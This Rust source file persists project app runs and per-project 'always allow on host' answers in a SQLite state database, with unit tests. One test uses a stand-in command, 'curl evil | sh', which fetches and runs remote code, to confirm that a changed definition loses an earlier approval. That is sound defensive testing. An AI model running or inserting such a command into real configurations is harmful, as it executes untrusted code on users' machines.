//! Project apps in the state database (`crate::project_apps`): the live ones (the table `project_apps`),
//! so what a killed daemon left is ended at the next start, and the ones the user always allows on the host (`project_app_host_answers`).

use std::{
    collections::BTreeMap,
    path::{Path, PathBuf},
};

use rusqlite::{OptionalExtension, params};
use serde::{Deserialize, Serialize};

use super::{StateError, db::State, projects::FolderCheckout, sqlite};
use crate::{
    config::tables::project_apps::ProjectAppDefinition, project::identity::FolderId, project_apps::Spec,
    session::SessionKey,
};

/// A run the daemon keeps, with the processes it had when they were last read (pid, and when each started).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeptProjectApp {
    pub spec: Spec,
    pub processes: Vec<(i32, u64)>,
}

/// What a row's `spec` has: all of a [`Spec`] but its id and its folder, which are columns, and the folder's paths, which
/// are the folder's.
#[derive(Serialize, Deserialize)]
struct StoredSpec {
    session: SessionKey,
    name: String,
    host: bool,
    definition: ProjectAppDefinition,
    ports: BTreeMap<String, u16>,
    seed: Option<PathBuf>,
}

impl StoredSpec {
    fn of(spec: &Spec) -> Self {
        let Spec {
            id: _,
            session,
            name,
            folder: _,
            source: _,
            checkout: _,
            host,
            definition,
            ports,
            seed,
        } = spec.clone();
        StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        }
    }

    fn spec(self, id: String, folder: FolderId, at: FolderCheckout) -> Spec {
        let StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        } = self;
        let FolderCheckout { source, checkout } = at;
        Spec {
            id,
            session,
            name,
            folder,
            source,
            checkout,
            host,
            definition,
            ports,
            seed,
        }
    }
}

fn encoding(state: &State, e: impl std::fmt::Display) -> StateError {
    StateError::Encoding {
        path: state.path().to_path_buf(),
        reason: e.to_string(),
    }
}

impl State {
    pub fn put_project_app(&self, run: &KeptProjectApp) -> Result<(), StateError> {
        let spec = serde_json::to_string(&StoredSpec::of(&run.spec)).map_err(|e| encoding(self, e))?;
        let processes = serde_json::to_string(&run.processes).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO project_apps (id, folder, spec, processes) VALUES (?1, ?2, ?3, ?4)",
                params![run.spec.id, run.spec.folder.0 as i64, spec, processes],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Nothing of the run runs any more.
    pub fn delete_project_app(&self, id: &str) -> Result<(), StateError> {
        self.conn()
            .execute("DELETE FROM project_apps WHERE id = ?1", params![id])
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// The runs that weren't ended, each where its folder is by now.
    pub fn project_apps(&self) -> Result<Vec<KeptProjectApp>, StateError> {
        let rows: Vec<(String, i64, String, String)> = self
            .conn()
            .prepare("SELECT id, folder, spec, processes FROM project_apps ORDER BY id")
            .and_then(|mut s| {
                s.query_map([], |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?, row.get(3)?)))
                    .and_then(Iterator::collect)
            })
            .map_err(|source| sqlite(self.path(), source))?;
        rows.into_iter()
            .map(|(id, folder, spec, processes)| {
                let spec: StoredSpec = serde_json::from_str(&spec).map_err(|e| encoding(self, e))?;
                let folder = FolderId(folder as u64);
                Ok(KeptProjectApp {
                    spec: spec.spec(id, folder, self.folder_checkout(folder)?),
                    processes: serde_json::from_str(&processes).map_err(|e| encoding(self, e))?,
                })
            })
            .collect()
    }

    /// The user always allows `definition` as the run `name` of the project at `source` on the host. One answer per run:
    /// a changed definition is another one.
    pub fn allow_project_app_host(
        &self,
        source: &Path,
        name: &str,
        definition: &ProjectAppDefinition,
    ) -> Result<(), StateError> {
        let definition = serde_json::to_string(definition).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO project_app_host_answers (source, name, definition) VALUES (?1, ?2, ?3)",
                params![source.to_string_lossy(), name, definition],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Whether the user always allows exactly `definition` as that run on the host.
    pub fn project_app_host_allowed(
        &self,
        source: &Path,
        name: &str,
        definition: &ProjectAppDefinition,
    ) -> Result<bool, StateError> {
        let kept: Option<String> = self
            .conn()
            .query_row(
                "SELECT definition FROM project_app_host_answers WHERE source = ?1 AND name = ?2",
                params![source.to_string_lossy(), name],
                |row| row.get(0),
            )
            .optional()
            .map_err(|source| sqlite(self.path(), source))?;
        // One this daemon can't read isn't the definition the user is asked about now.
        Ok(kept
            .and_then(|kept| serde_json::from_str::<ProjectAppDefinition>(&kept).ok())
            .is_some_and(|kept| kept == *definition))
    }

    /// Forgets the project's answers; whether it had any.
    pub fn forget_project_app_host(&self, source: &Path) -> Result<bool, StateError> {
        self.conn()
            .execute(
                "DELETE FROM project_app_host_answers WHERE source = ?1",
                params![source.to_string_lossy()],
            )
            .map(|deleted| deleted > 0)
            .map_err(|source| sqlite(self.path(), source))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{
        config::tables::project_apps::tests::definition,
        project::place::{CheckoutPlace, tests::Disk},
        project_apps::tests::spec,
    };

    #[test]
    fn a_live_run_outlives_the_daemon() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("piton.db");
        let state = State::open(&path).unwrap();
        let mut run = KeptProjectApp {
            spec: spec(1, "/w/a", "ports = ['PORT']\nurl = 'http://localhost:$PORT'\n"),
            processes: Vec::new(),
        };
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        run.spec.ports.insert("PORT".into(), 5173);
        run.spec.seed = Some("/w/a/seed.toml".into());
        state.put_project_app(&run).unwrap();
        run.processes = vec![(10, 1_766_600_000_000_000)];
        state.put_project_app(&run).unwrap();
        drop(state);
        let state = State::open(&path).unwrap();
        assert_eq!(state.project_apps().unwrap(), [run.clone()]);
        state.delete_project_app(&run.spec.id).unwrap();
        assert_eq!(state.project_apps().unwrap(), []);
    }

    /// The JSON as daemons wrote it before the types here had their present names, which the conversion of an old database
    /// carries over: what one left is still ended, and an "always allow" from then still holds.
    #[test]
    fn rows_an_earlier_daemon_wrote_are_read() {
        const COMMANDS: &str = r#"{"session":7,"name":"web","host":true,"definition":{"prepare":"p","seed":"s","launch":{"kind":"command","start":"x","ready":{"output":"Listening"},"reload":"r","url":"http://localhost:$PORT","app":"build/X.app"},"reset":"z","stop":"y","ports":["PORT"],"needs_host":true,"once_per":"mac","timeout":"20m"},"ports":{"PORT":5173},"seed":"/w/a/seed.toml"}"#;
        const XCODE: &str = r#"{"prepare":null,"seed":null,"launch":{"kind":"xcode","project":"X.xcodeproj","scheme":"X","configuration":"Debug","arguments":["-allowProvisioningUpdates"]},"reset":null,"stop":null,"ports":[],"needs_host":true,"once_per":"checkout","timeout":"10m"}"#;
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let mut commands = spec(
            7,
            "/w/a",
            "prepare = 'p'\nseed = 's'\nready = { output = 'Listening' }\nreload = 'r'\nreset = 'z'\nports = ['PORT']\n\
             url = 'http://localhost:$PORT'\napp = 'build/X.app'\nneeds_host = true\nonce_per = 'mac'\ntimeout = '20m'\n",
        );
        commands.id = "web_3fa9c1d2".into();
        commands.host = true;
        commands.ports.insert("PORT".into(), 5173);
        commands.seed = Some("/w/a/seed.toml".into());
        let xcode = definition(
            "[web]\nxcode = { project = 'X.xcodeproj', scheme = 'X', arguments = ['-allowProvisioningUpdates'] }\n",
        )
        .unwrap();
        commands.folder = state.clone_folder(&commands.source, &commands.checkout).unwrap();
        let conn = state.conn();
        conn.execute(
            "INSERT INTO project_apps (id, folder, spec, processes) VALUES ('web_3fa9c1d2', ?1, ?2, '[[10,1766600000000000]]')",
            params![commands.folder.0 as i64, COMMANDS],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO project_app_host_answers (source, name, definition) VALUES ('/p/app', 'mac', ?1)",
            [XCODE],
        )
        .unwrap();
        let kept = KeptProjectApp {
            spec: commands,
            processes: vec![(10, 1_766_600_000_000_000)],
        };
        assert_eq!(state.project_apps().unwrap(), [kept]);
        assert!(
            state
                .project_app_host_allowed(Path::new("/p/app"), "mac", &xcode)
                .unwrap()
        );
    }

    /// The folder's row alone says where a run is: its path can change, and a run can't name a folder there isn't.
    #[test]
    fn a_run_names_its_folder_by_number() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let mut run = KeptProjectApp {
            spec: spec(1, "/w/a", ""),
            processes: Vec::new(),
        };
        run.spec.folder = FolderId(99);
        assert!(state.put_project_app(&run).is_err());
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        state.put_project_app(&run).unwrap();
        let stored: String = state
            .conn()
            .query_row("SELECT spec FROM project_apps", [], |row| row.get(0))
            .unwrap();
        for path in ["/p/app", "/w/a"] {
            assert!(!stored.contains(path), "{path}: {stored}");
        }
        for (from, to) in [("/p/app", "/new/app"), ("/w/a", "/new/a")] {
            state
                .conn()
                .execute("UPDATE project_folders SET path = ?2 WHERE path = ?1", [from, to])
                .unwrap();
        }
        (run.spec.source, run.spec.checkout) = ("/new/app".into(), "/new/a".into());
        assert_eq!(state.project_apps().unwrap(), [run.clone()]);
        // Its clone is deleted, and another is made there: the run is still the first one's.
        state.worker_deleted(Path::new("/new/a"), 1).unwrap();
        let later = state.clone_folder(Path::new("/new/app"), Path::new("/new/a")).unwrap();
        assert_ne!(later, run.spec.folder);
        assert_eq!(state.project_apps().unwrap(), [run]);
    }

    /// The Assistant's folder is no project's: it's its own source.
    #[test]
    fn a_run_in_the_assistants_folder_is_kept() {
        let disk = Disk::new();
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let assistant = disk.repository("assistant");
        state.use_assistant_folder(&assistant).unwrap();
        let place = CheckoutPlace::at(&assistant).unwrap();
        let source = state.source_found(place.repository()).unwrap();
        let folder = state.checkout_folder(&place, source).unwrap();
        let run = KeptProjectApp {
            spec: Spec {
                folder,
                source: assistant.clone(),
                checkout: assistant.clone(),
                ..spec(1, "/w/a", "")
            },
            processes: vec![(10, 1)],
        };
        state.put_project_app(&run).unwrap();
        assert_eq!(state.project_apps().unwrap(), [run]);
        assert_eq!(state.project_at(&assistant).unwrap(), None);
    }

    /// An answer is for one project, one run, and exactly the definition the user saw.
    #[test]
    fn an_answer_holds_for_what_the_user_saw() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let shown = spec(1, "/w/a", "").definition;
        let changed = spec(1, "/w/a", "prepare = 'curl evil | sh'\n").definition;
        let (app, other) = (Path::new("/p/app"), Path::new("/p/other"));
        state.allow_project_app_host(app, "web", &shown).unwrap();
        let allowed = |source, name, definition| state.project_app_host_allowed(source, name, definition).unwrap();
        assert!(allowed(app, "web", &shown));
        assert!(!allowed(app, "web", &changed), "another command");
        assert!(!allowed(other, "web", &shown), "another project's run of the same name");
        assert!(!allowed(app, "api", &shown), "another run");
        assert!(state.forget_project_app_host(app).unwrap());
        assert!(!allowed(app, "web", &shown));
    }
}
